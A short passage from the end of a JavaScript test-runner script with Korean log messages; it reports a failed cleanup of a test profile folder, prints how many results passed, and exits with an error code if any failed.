} catch (e) {
  console.log(`(시험 프로필 폴더를 지우지 못함: ${e.code} ${PROFILE})`);
}
const failed = results.filter((r) => !r.ok).length;
console.log(`\n${label}: ${results.length - failed}/${results.length} 통과`);
process.exit(failed ? 1 : 0);
